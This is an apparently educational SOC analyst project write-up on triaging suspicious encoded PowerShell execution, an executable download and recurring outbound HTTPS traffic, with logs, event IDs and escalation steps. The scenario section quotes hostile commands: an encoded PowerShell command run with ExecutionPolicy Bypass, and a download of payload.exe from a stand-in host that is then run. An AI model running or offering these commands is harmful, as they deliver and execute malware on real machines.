
# Suspicious PowerShell Execution and Outbound HTTPS Investigation

## Project Overview

This project demonstrates a SOC Analyst L1 investigation into suspicious PowerShell execution, executable downloads and recurring outbound HTTPS connections.

## Investigation Scenario

A Windows endpoint generates an alert involving:

| Field | Observed Value |
|---|---|
| Internal IP | 192.168.1.25 |
| External IP | 185.199.108.153 |
| Destination Port | 443 |
| Protocol | TCP |
| Process | powershell.exe |
| Connection Frequency | Every 60 seconds |
| Connection Duration | 5 seconds |
| Data Sent | 25 MB over 10 minutes |

A suspicious PowerShell command is also identified:

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand <BASE64>
```

Further analysis reveals a possible executable download:

```powershell
Invoke-WebRequest -Uri "http://suspicious-example.com/payload.exe" -OutFile "$env:TEMP\update.exe"

Start-Process "$env:TEMP\update.exe"
```

## Investigation Objectives

1. Identify suspicious PowerShell execution.
2. Investigate recurring outbound HTTPS connections.
3. Determine the process responsible for network activity.
4. Identify potential executable downloads.
5. Assess whether data exfiltration may have occurred.
6. Document findings and escalation recommendations.

## Investigation Methodology

### 1. Process Investigation

Identify:
- Process ID.
- Parent process ID.
- User account.
- Executable path.
- Command-line arguments.

Tools:
- PowerShell
- Windows Event Viewer
- Sysmon

### 2. PowerShell Command Analysis

Investigate:
- ExecutionPolicy Bypass.
- EncodedCommand.
- Base64-decoded content.
- Suspicious downloads.
- Child process creation.

Relevant logs:
- Windows Event ID 4688.
- PowerShell Event ID 4104, when script block logging is enabled.
- Sysmon Event ID 1.

### 3. Network Investigation

Investigate:
- Internal and external IP addresses.
- Destination ports.
- DNS queries.
- Connection frequency.
- Outbound data volume.
- Firewall and proxy logs.

Relevant Sysmon events:
- Event ID 3: Network connection.
- Event ID 22: DNS query.

### 4. Executable Investigation

Investigate the downloaded executable:
- SHA256 hash.
- Digital signature.
- File metadata.
- Antivirus detections.
- Threat intelligence reputation.
- Process and network behaviour.

Unknown executables should be analysed in an isolated environment, not executed on a production endpoint.

### 5. Potential Data Exfiltration

Correlate:
- Confidential file access.
- Outbound HTTPS connections.
- Network flow records.
- Proxy logs.
- Transferred data volume.
- Destination reputation.

HTTPS traffic alone does not establish data exfiltration.

## Initial Assessment

The combination of encoded PowerShell execution, a possible executable download, recurring outbound HTTPS connections and significant outbound traffic warrants further investigation.

These indicators are suspicious but do not independently establish malware infection or successful data exfiltration.

## Recommended SOC L1 Actions

1. Preserve relevant endpoint and network logs.
2. Identify the responsible process and user.
3. Decode and inspect suspicious commands.
4. Investigate the external destination.
5. Verify the downloaded executable.
6. Correlate endpoint, DNS, firewall and proxy telemetry.
7. Escalate suspected compromise to SOC L2.
8. Coordinate containment through approved incident response procedures.

## Project Status

**Status:** Investigation methodology documented; practical validation pending.

## Evidence To Collect

- [ ] PowerShell command-line evidence.
- [ ] Process ancestry screenshots.
- [ ] Windows Security event screenshots.
- [ ] Sysmon event evidence.
- [ ] DNS investigation results.
- [ ] Network connection CSV.
- [ ] Executable SHA256 and signature results.
- [ ] Final investigation timeline.
- [ ] SOC incident report.

## Skills Demonstrated

- Windows Event Log Analysis
- PowerShell Investigation
- Network Traffic Analysis
- SIEM Investigation Concepts
- Process Monitoring
- Threat Detection
- Incident Triage
- Incident Escalation
- Digital Forensics Fundamentals

## Disclaimer

This project uses an educational investigation scenario. The IP addresses, commands and observations are scenario inputs, not proof of a real security incident. Practical findings will be added after lab validation.
